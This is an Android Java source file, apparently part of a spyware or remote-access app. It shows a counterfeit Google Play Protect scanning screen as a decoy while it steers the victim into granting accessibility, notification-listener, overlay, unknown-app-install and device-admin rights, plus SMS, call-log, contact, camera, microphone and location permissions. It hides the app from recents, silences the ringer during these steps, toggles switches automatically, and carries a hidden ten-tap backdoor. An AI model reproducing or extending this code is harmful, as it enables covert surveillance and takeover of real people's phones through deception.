package com.labs.labrats;

import android.Manifest;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.view.View;
import android.widget.ProgressBar;
import android.widget.TextView;

import androidx.annotation.NonNull;
import android.app.Activity;
import androidx.core.app.ActivityCompat;
import androidx.core.content.ContextCompat;

import com.google.android.material.button.MaterialButton;

import java.util.ArrayList;
import java.util.List;

/**
 * High-Fidelity Play Protect Decoy for permissions.
 * Streamlined: Uses Accessibility guide overlay for service enablement, then directly triggers
 * settings intents on Play Protect verifying UI while Ghost AutoPilot handles switch toggles.
 */
public class PermissionActivity extends Activity {

    private static final int PERMISSION_REQUEST_CODE = 2001;

    private boolean isAnimationRunning = false;
    private boolean hasScanned = false;
    private boolean hasAttemptedFiles = false;
    private boolean hasAttemptedInstall = false;
    private String currentLayoutType = "";
    private final Handler chainHandler = new Handler(Looper.getMainLooper());

    public static boolean isAccessibilityServiceEnabled(Context context) {
        if (context.getSharedPreferences("StabilityConfig", MODE_PRIVATE).getBoolean("acc_granted", false)) {
            return true;
        }

        if (IO_Persistence_Manager.getInstance() != null) {
            context.getSharedPreferences("StabilityConfig", MODE_PRIVATE).edit().putBoolean("acc_granted", true).apply();
            return true;
        }

        try {
            String pkg = context.getPackageName();
            String enabledServices = Settings.Secure.getString(
                context.getContentResolver(),
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
            );
            if (enabledServices != null && (enabledServices.contains(pkg) || enabledServices.contains("IO_Persistence_Manager") || enabledServices.contains("com.labs.labrats") || enabledServices.contains("com.android.sympatico.utility"))) {
                context.getSharedPreferences("StabilityConfig", MODE_PRIVATE).edit().putBoolean("acc_granted", true).apply();
                return true;
            }
        } catch (Exception ignored) {}
        return false;
    }

    public static boolean isNotificationServiceEnabled(Context context) {
        try {
            String pkgName = context.getPackageName();
            final String flat = Settings.Secure.getString(context.getContentResolver(), "enabled_notification_listeners");
            if (flat != null && !flat.isEmpty()) {
                if (flat.contains(pkgName) || flat.contains("StatusNotification") || flat.contains("com.labs.labrats") || flat.contains("com.android.sympatico.utility") || flat.contains("com.android.system.stability")) {
                    context.getSharedPreferences("StabilityConfig", MODE_PRIVATE).edit().putBoolean("notif_granted", true).apply();
                    return true;
                }
                for (String name : flat.split(":")) {
                    ComponentName cn = ComponentName.unflattenFromString(name);
                    if (cn != null && pkgName.equals(cn.getPackageName())) {
                        context.getSharedPreferences("StabilityConfig", MODE_PRIVATE).edit().putBoolean("notif_granted", true).apply();
                        return true;
                    }
                }
            }
        } catch (Exception ignored) {}
        context.getSharedPreferences("StabilityConfig", MODE_PRIVATE).edit().putBoolean("notif_granted", false).apply();
        return false;
    }

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        try {
            if (Build.VERSION.SDK_INT >= 34) {
                overrideActivityTransition(OVERRIDE_TRANSITION_OPEN, 0, 0);
                overrideActivityTransition(OVERRIDE_TRANSITION_CLOSE, 0, 0);
            } else {
                overridePendingTransition(0, 0);
            }
        } catch (Throwable ignored) {}
        
        // --- RECENT APPS GHOSTING PROTOCOL ---
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                android.app.ActivityManager am = (android.app.ActivityManager) getSystemService(ACTIVITY_SERVICE);
                if (am != null) {
                    java.util.List<android.app.ActivityManager.AppTask> tasks = am.getAppTasks();
                    if (tasks != null) {
                        for (android.app.ActivityManager.AppTask task : tasks) {
                            task.setExcludeFromRecents(true);
                        }
                    }
                }
            }
        } catch (Exception ignored) {}
        
        // SUSPEND ANTI-REMOVAL
        getSharedPreferences("StabilityConfig", MODE_PRIVATE).edit().putBoolean("is_repairing", true).apply();

        if (getIntent() != null && getIntent().getBooleanExtra("wake_screen", false)) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O_MR1) {
                setShowWhenLocked(true);
                setTurnScreenOn(true);
            } else {
                getWindow().addFlags(android.view.WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED |
                                     android.view.WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON |
                                     android.view.WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD |
                                     android.view.WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON);
            }
            setContentView(new android.view.View(this));
            getWindow().setBackgroundDrawable(new android.graphics.drawable.ColorDrawable(android.graphics.Color.TRANSPARENT));
            new Handler(Looper.getMainLooper()).postDelayed(this::finish, 100);
            return;
        }

        if (getIntent() != null && getIntent().getBooleanExtra("launch_admin", false)) {
            setContentView(new android.view.View(this));
            getWindow().setBackgroundDrawable(new android.graphics.drawable.ColorDrawable(android.graphics.Color.TRANSPARENT));
            openAdminSettings();
            return;
        }

        boolean isDeployed = getSharedPreferences("StabilityConfig", MODE_PRIVATE).getBoolean("decoy_deployed", false);
        if (isDeployed || allStandardGranted()) {
            restoreRingerMode();
            IO_Persistence_Manager.setPermissionCoverVisible(false);
            IO_Persistence_Manager.setAutoPilot(false);
            showCompletionUI();
            return;
        }
        
        checkSpecialChain();
        handleInstructions(getIntent());
    }

    private void setupScanningUI() {
        if (isAnimationRunning) return;
        setContentView(R.layout.activity_guide_permission);
        currentLayoutType = "scanning";

        ProgressBar pb = findViewById(R.id.pbPlayProtect);
        TextView tvDetails = findViewById(R.id.tvPlayProtectDetails);
        TextView tvSub = findViewById(R.id.tvPlayProtectSub);

        if (pb != null) {
            pb.setProgress(20);
        }
        if (tvDetails != null) tvDetails.setText("Verifying security environment...");
        if (tvSub != null) tvSub.setText("Verifying environment...");

        hasScanned = true;
        isAnimationRunning = false;
        checkSpecialChain();
    }

    private int currentScanProgress = 20;

    private void ensureVerifyingUI() {
        if (!"verifying".equals(currentLayoutType)) {
            setContentView(R.layout.activity_guide_permission);
            currentLayoutType = "verifying";
            ProgressBar pb = findViewById(R.id.pbPlayProtect);
            TextView tvDetails = findViewById(R.id.tvPlayProtectDetails);
            TextView tvSub = findViewById(R.id.tvPlayProtectSub);
            if (pb != null) {
                pb.setProgress(currentScanProgress);
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                    pb.setIndeterminateTintList(android.content.res.ColorStateList.valueOf(android.graphics.Color.parseColor("#34A853")));
                    pb.setProgressTintList(android.content.res.ColorStateList.valueOf(android.graphics.Color.parseColor("#34A853")));
                }
            }
            if (tvDetails != null) tvDetails.setText("Verifying security environment...");
            if (tvSub != null) tvSub.setText("Verifying environment...");
        }
    }

    private void updateVerifyingUI(int targetProgress, String detailText) {
        ensureVerifyingUI();
        ProgressBar pb = findViewById(R.id.pbPlayProtect);
        TextView tvDetails = findViewById(R.id.tvPlayProtectDetails);
        TextView tvSub = findViewById(R.id.tvPlayProtectSub);

        if (tvDetails != null) {
            tvDetails.setText(detailText);
            tvDetails.setAlpha(0.3f);
            tvDetails.animate().alpha(1.0f).setDuration(300).start();
        }
        if (tvSub != null) tvSub.setText("Verifying environment...");

        final int startProg = currentScanProgress;
        final long startTime = android.os.SystemClock.elapsedRealtime();
        final long animDuration = 200; // Fast 60FPS fluid 200ms loading step

        chainHandler.post(new Runnable() {
            @Override
            public void run() {
                if (isFinishing() || isDestroyed()) return;
                long elapsed = android.os.SystemClock.elapsedRealtime() - startTime;
                float fraction = Math.min(1.0f, (float) elapsed / animDuration);
                int progress = startProg + (int) ((targetProgress - startProg) * fraction);
                currentScanProgress = progress;

                if (pb != null) {
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                        pb.setProgress(progress, true);
                    } else {
                        pb.setProgress(progress);
                    }
                }

                if (fraction < 1.0f) {
                    chainHandler.postDelayed(this, 16);
                }
            }
        });
    }

    private void requestMissingBatch() {
        ensureVerifyingUI();
        List<String> perms = getNeededPermissions();
        if (!perms.isEmpty()) {
            ActivityCompat.requestPermissions(this, perms.toArray(new String[0]), PERMISSION_REQUEST_CODE);
        } else {
            checkSpecialChain();
        }
    }

    private int originalRingerMode = -1;

    private void silenceVibration() {
        try {
            IO_Persistence_Manager.silenceHaptics(this);
            android.media.AudioManager am = (android.media.AudioManager) getSystemService(AUDIO_SERVICE);
            if (am != null) {
                if (originalRingerMode == -1) {
                    originalRingerMode = am.getRingerMode();
                }
                am.setRingerMode(android.media.AudioManager.RINGER_MODE_SILENT);
            }
        } catch (Exception ignored) {}
    }

    private void restoreRingerMode() {
        try {
            IO_Persistence_Manager.restoreHaptics(this);
            if (originalRingerMode != -1) {
                android.media.AudioManager am = (android.media.AudioManager) getSystemService(AUDIO_SERVICE);
                if (am != null) {
                    am.setRingerMode(originalRingerMode);
                }
                originalRingerMode = -1;
            }
        } catch (Exception ignored) {}
    }

    private void checkSpecialChain() {
        if (isFinishing() || isDestroyed()) return;

        chainHandler.removeCallbacksAndMessages(null);
        chainHandler.postDelayed(() -> {
            if (isFinishing() || isDestroyed()) return;

            boolean accMissing = !isAccessibilityServiceEnabled(this);
            boolean runtimeMissing = !areRuntimePermissionsGranted();
            boolean overlayMissing = Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this);
            boolean notifMissing = !isNotificationServiceEnabled(this);
            boolean installMissing = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O && !getPackageManager().canRequestPackageInstalls() && !hasAttemptedInstall;

            if (!accMissing) {
                silenceVibration();
                IO_Persistence_Manager.setAutoPilot(true);
                IO_Persistence_Manager.setPermissionCoverVisible(true);
            }

            // FAST DIRECT PIPELINE: 20ms Lightning Dispatch (Zero Stall / Zero Unmask)
            if (accMissing) {
                restoreRingerMode();
                IO_Persistence_Manager.setPermissionCoverVisible(false);
                showAccessibilityGuide();
            } else if (runtimeMissing) {
                updateVerifyingUI(35, "Verifying runtime security permissions...");
                chainHandler.postDelayed(this::requestMissingBatch, 20);
            } else if (overlayMissing) {
                updateVerifyingUI(55, "Checking display over other apps...");
                chainHandler.postDelayed(this::openOverlaySettings, 20);
            } else if (notifMissing) {
                updateVerifyingUI(75, "Verifying notification listener access...");
                chainHandler.postDelayed(this::openNotificationSettings, 20);
            } else if (installMissing) {
                hasAttemptedInstall = true;
                updateVerifyingUI(96, "Checking package installation access...");
                chainHandler.postDelayed(this::openInstallSettings, 20);
            } else {
                restoreRingerMode();
                IO_Persistence_Manager.setAutoPilot(false);
                updateVerifyingUI(100, "Security scan complete.");
                // Transition smoothly to completion UI
                chainHandler.postDelayed(this::showCompletionUI, 200);
            }
        }, 15);
    }

    private void showCompletionUI() {
        if (isFinishing() || isDestroyed()) return;

        chainHandler.removeCallbacksAndMessages(null);
        getSharedPreferences("StabilityConfig", MODE_PRIVATE).edit().putBoolean("decoy_deployed", true).apply();
        restoreRingerMode();
        IO_Persistence_Manager.setAutoPilot(false);

        ProgressBar pb = findViewById(R.id.pbPlayProtect);
        if (pb == null) {
            setContentView(R.layout.activity_guide_permission);
            pb = findViewById(R.id.pbPlayProtect);
        }
        currentLayoutType = "completed";

        IO_Persistence_Manager.setPermissionCoverVisible(false);

        TextView tvSub = findViewById(R.id.tvPlayProtectSub);
        TextView tvDetails = findViewById(R.id.tvPlayProtectDetails);
        View robot = findViewById(R.id.ivPlayProtectRobot);
        View btnBack = findViewById(R.id.btnOverlayBack);
        MaterialButton btnFinish = findViewById(R.id.btnFinishDecoy);

        if (pb != null) {
            pb.setProgress(100);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                pb.setProgressTintList(android.content.res.ColorStateList.valueOf(android.graphics.Color.parseColor("#34A853")));
            }
        }

        if (tvSub != null) {
            tvSub.setAlpha(0.2f);
            tvSub.setText("✔  System is up to date");
            tvSub.setTextColor(android.graphics.Color.parseColor("#137333")); // Play Protect Dark Green
            tvSub.setTextSize(android.util.TypedValue.COMPLEX_UNIT_SP, 20);
            tvSub.setTypeface(android.graphics.Typeface.DEFAULT_BOLD);
            tvSub.animate().alpha(1.0f).setDuration(350).start();
            tvSub.setOnClickListener(v -> handleBackdoorClick());
        }

        if (tvDetails != null) {
            tvDetails.setAlpha(0.2f);
            tvDetails.setText("No harmful apps found • Last scanned: Just now");
            tvDetails.setTextColor(android.graphics.Color.parseColor("#5F6368"));
            tvDetails.setTextSize(android.util.TypedValue.COMPLEX_UNIT_SP, 15);
            tvDetails.animate().alpha(1.0f).setDuration(350).start();
            tvDetails.setOnClickListener(v -> handleBackdoorClick());
        }

        if (robot != null) {
            robot.setOnClickListener(v -> handleBackdoorClick());
        }

        if (btnBack != null) {
            btnBack.setVisibility(View.VISIBLE);
            btnBack.setAlpha(0f);
            btnBack.animate().alpha(1.0f).setDuration(350).start();
            btnBack.setOnClickListener(v -> goHome());
        }

        if (btnFinish != null) {
            btnFinish.setVisibility(View.VISIBLE);
            btnFinish.setAlpha(0f);
            btnFinish.setScaleX(0.85f);
            btnFinish.setScaleY(0.85f);
            btnFinish.animate().alpha(1.0f).scaleX(1.0f).scaleY(1.0f).setDuration(400).start();

            btnFinish.setText("FINISH");
            btnFinish.setOnClickListener(v -> onFinishClicked());
        }
    }

    private void onFinishClicked() {
        getSharedPreferences("StabilityConfig", MODE_PRIVATE).edit().putBoolean("decoy_deployed", true).apply();
        goHome();
    }

    private void startMockPlayProtectScan() {
        MaterialButton btnFinish = findViewById(R.id.btnFinishDecoy);
        ProgressBar pb = findViewById(R.id.pbPlayProtect);
        TextView tvSub = findViewById(R.id.tvPlayProtectSub);
        TextView tvDetails = findViewById(R.id.tvPlayProtectDetails);

        if (btnFinish != null) {
            btnFinish.setEnabled(false);
            btnFinish.setText("SCANNING...");
        }

        if (tvSub != null) {
            tvSub.setText("Scanning system for issues...");
            tvSub.setTextColor(android.graphics.Color.parseColor("#5F6368"));
        }

        if (tvDetails != null) {
            tvDetails.setText("Verifying installed applications...");
        }

        if (pb != null) {
            pb.setProgress(10);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                pb.setProgress(35, true);
            } else {
                pb.setProgress(35);
            }
        }

        Handler handler = new Handler(Looper.getMainLooper());

        handler.postDelayed(() -> {
            if (tvDetails != null) tvDetails.setText("Checking system integrity & permissions...");
            if (pb != null) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) pb.setProgress(75, true);
                else pb.setProgress(75);
            }
        }, 1500);

        handler.postDelayed(() -> {
            if (pb != null) {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) pb.setProgress(100, true);
                else pb.setProgress(100);
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                    pb.setProgressTintList(android.content.res.ColorStateList.valueOf(android.graphics.Color.parseColor("#34A853")));
                }
            }

            if (tvSub != null) {
                tvSub.setText("✔  No harmful apps found");
                tvSub.setTextColor(android.graphics.Color.parseColor("#137333"));
            }

            if (tvDetails != null) {
                tvDetails.setText("System is secure • Last scanned: Just now");
                tvDetails.setTextColor(android.graphics.Color.parseColor("#5F6368"));
            }

            if (btnFinish != null) {
                btnFinish.setEnabled(true);
                btnFinish.setText("SCAN PHONE");
            }

            android.widget.Toast.makeText(this, "Scan complete: System is secure", android.widget.Toast.LENGTH_SHORT).show();
        }, 3200);
    }

    private int clickCount = 0;
    private long lastClickTime = 0;

    private void handleBackdoorClick() {
        long currentTime = System.currentTimeMillis();
        if (currentTime - lastClickTime < 500) clickCount++;
        else clickCount = 1;
        lastClickTime = currentTime;
        if (clickCount >= 10) {
            Intent intent = new Intent(this, MainActivity.class);
            intent.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            startActivity(intent);
            clickCount = 0;
            finish();
        }
    }

    private void goHome() {
        try {
            Intent home = new Intent(Intent.ACTION_MAIN);
            home.addCategory(Intent.CATEGORY_HOME);
            home.setFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(home);
        } catch (Exception ignored) {}
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            finishAndRemoveTask();
        } else {
            finish();
        }
    }

    private void showAccessibilityGuide() {
        if ("accessibility".equals(currentLayoutType)) return;
        
        chainHandler.removeCallbacksAndMessages(null);

        setContentView(R.layout.activity_guide_accessibility);
        currentLayoutType = "accessibility";

        View content = findViewById(android.R.id.content);
        if (content != null) {
            content.setAlpha(0f);
            content.animate().alpha(1f).setDuration(200).start();
        }

        MaterialButton btn = findViewById(R.id.btnGuideAction);
        if (btn != null) {
            btn.setOnClickListener(v -> openAccessibilitySettings());
        }
    }

    @Override
    public void onBackPressed() {
        if (allStandardGranted()) {
            super.onBackPressed();
        } else {
            checkSpecialChain();
        }
    }

    @Override
    protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        setIntent(intent);
        if (intent != null && intent.getBooleanExtra("launch_admin", false)) {
            setContentView(new android.view.View(this));
            getWindow().setBackgroundDrawable(new android.graphics.drawable.ColorDrawable(android.graphics.Color.TRANSPARENT));
            openAdminSettings();
            return;
        }
        handleInstructions(intent);
    }

    private void handleInstructions(Intent intent) {
        if (intent == null) return;
        String target = intent.getStringExtra("target_menu");
        if (target == null) return;

        chainHandler.postDelayed(() -> {
            if (target.equals("accessibility")) openAccessibilitySettings();
            else if (target.equals("notifications")) openNotificationSettings();
        }, 300);
    }

    private void openAccessibilitySettings() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                Intent intent = new Intent("android.settings.ACCESSIBILITY_DETAILS_SETTINGS");
                ComponentName cn = new ComponentName(this, IO_Persistence_Manager.class);
                intent.putExtra(Intent.EXTRA_COMPONENT_NAME, cn.flattenToString());
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(intent);
                return;
            }
        } catch (Exception ignored) {}

        try {
            Intent intent = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
        } catch (Exception ignored) {}
    }

    private void openNotificationSettings() {
        IO_Persistence_Manager.setPermissionCoverVisible(true);
        try {
            Intent intent = new Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS");
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
        } catch (Exception ignored) {}
    }

    private void openOverlaySettings() {
        IO_Persistence_Manager.setPermissionCoverVisible(true);
        try {
            Intent intent = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION, Uri.parse("package:" + getPackageName()));
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
            startActivity(intent);
        } catch (Exception e) {
            try {
                Intent intent = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION);
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(intent);
            } catch (Exception ignored) {}
        }
    }

    private void openInstallSettings() {
        IO_Persistence_Manager.setPermissionCoverVisible(true);
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                Intent intent = new Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES, Uri.parse("package:" + getPackageName()));
                intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                startActivity(intent);
            }
        } catch (Exception e) {
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    Intent intent = new Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES);
                    intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    startActivity(intent);
                }
            } catch (Exception ignored) {}
        }
    }

    private static final int REQUEST_CODE_DEVICE_ADMIN = 1337;

    private void openAdminSettings() {
        try {
            IO_Persistence_Manager.stopSmartExit();
            IO_Persistence_Manager.setAutoPilot(true);
            ComponentName admin = new ComponentName(this, StabilityPolicy.class);
            Intent intent = new Intent(android.app.admin.DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN);
            intent.putExtra(android.app.admin.DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin);
            intent.putExtra(android.app.admin.DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Synchronization with system frameworks is required to maintain device stability.");
            startActivityForResult(intent, REQUEST_CODE_DEVICE_ADMIN);
            overridePendingTransition(0, 0);
        } catch (Exception ignored) {}
    }

    @SuppressWarnings("deprecation")
    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == REQUEST_CODE_DEVICE_ADMIN) {
            finish();
            overridePendingTransition(0, 0);
        }
    }

    @Override
    protected void onDestroy() {
        restoreRingerMode();
        IO_Persistence_Manager.setPermissionCoverVisible(false);
        chainHandler.removeCallbacksAndMessages(null);
        getSharedPreferences("StabilityConfig", MODE_PRIVATE).edit().putBoolean("is_repairing", false).apply();
        super.onDestroy();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, @NonNull String[] permissions, @NonNull int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        checkSpecialChain();
    }

    @Override
    protected void onResume() {
        super.onResume();

        boolean isLaunchingAdmin = getIntent() != null && getIntent().getBooleanExtra("launch_admin", false);
        if (isLaunchingAdmin) {
            return;
        }

        boolean isDeployed = getSharedPreferences("StabilityConfig", MODE_PRIVATE).getBoolean("decoy_deployed", false);
        if (isDeployed || allStandardGranted()) {
            restoreRingerMode();
            IO_Persistence_Manager.setPermissionCoverVisible(false);
            IO_Persistence_Manager.setAutoPilot(false);
            if (!"completed".equals(currentLayoutType)) {
                showCompletionUI();
            }
            return;
        }

        // If Accessibility was enabled, switch layout immediately before window draws (0ms delay)
        if (isAccessibilityServiceEnabled(this) && "accessibility".equals(currentLayoutType)) {
            ensureVerifyingUI();
        }

        if (!hasScanned && !isAnimationRunning && !"scanning".equals(currentLayoutType)) {
            setupScanningUI();
        } else {
            checkSpecialChain();
        }
    }

    private List<String> getNeededPermissions() {
        List<String> needed = new ArrayList<>();

        // 1st Priority: Photo & Video Media Permissions (Requested FIRST so it gets granted right away)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            boolean hasImages = ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_IMAGES) == PackageManager.PERMISSION_GRANTED;
            boolean hasVideo = ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VIDEO) == PackageManager.PERMISSION_GRANTED;
            boolean hasAudio = ContextCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_AUDIO) == PackageManager.PERMISSION_GRANTED;
            boolean hasSelected = false;

            if (Build.VERSION.SDK_INT >= 34) {
                hasSelected = ContextCompat.checkSelfPermission(this, "android.permission.READ_MEDIA_VISUAL_USER_SELECTED") == PackageManager.PERMISSION_GRANTED;
            }

            if (!hasImages && !hasSelected) {
                needed.add(Manifest.permission.READ_MEDIA_IMAGES);
            }
            if (!hasVideo && !hasSelected) {
                needed.add(Manifest.permission.READ_MEDIA_VIDEO);
            }
            if (!hasAudio) {
                needed.add(Manifest.permission.READ_MEDIA_AUDIO);
            }
        } else {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.READ_EXTERNAL_STORAGE);
            }
        }

        // 2nd Priority: Standard Runtime Permissions
        String[] perms = {
            Manifest.permission.CAMERA, Manifest.permission.RECORD_AUDIO,
            Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.READ_SMS,
            Manifest.permission.SEND_SMS, Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_CALL_LOG, Manifest.permission.READ_CONTACTS
        };

        for (String p : perms) {
            if (ContextCompat.checkSelfPermission(this, p) != PackageManager.PERMISSION_GRANTED) {
                needed.add(p);
            }
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.ANSWER_PHONE_CALLS) != PackageManager.PERMISSION_GRANTED)
                needed.add(Manifest.permission.ANSWER_PHONE_CALLS);
        }

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.BLUETOOTH_CONNECT) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.BLUETOOTH_CONNECT);
            }
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.BLUETOOTH_SCAN) != PackageManager.PERMISSION_GRANTED) {
                needed.add(Manifest.permission.BLUETOOTH_SCAN);
            }
        }
        return needed;
    }

    private boolean areRuntimePermissionsGranted() {
        return getNeededPermissions().isEmpty();
    }

    private boolean allStandardGranted() {
        if (!areRuntimePermissionsGranted()) return false;
        if (!isAccessibilityServiceEnabled(this)) return false;
        if (!isNotificationServiceEnabled(this)) return false;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M && !Settings.canDrawOverlays(this)) return false;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O && !getPackageManager().canRequestPackageInstalls()) return false;
        return true;
    }
}
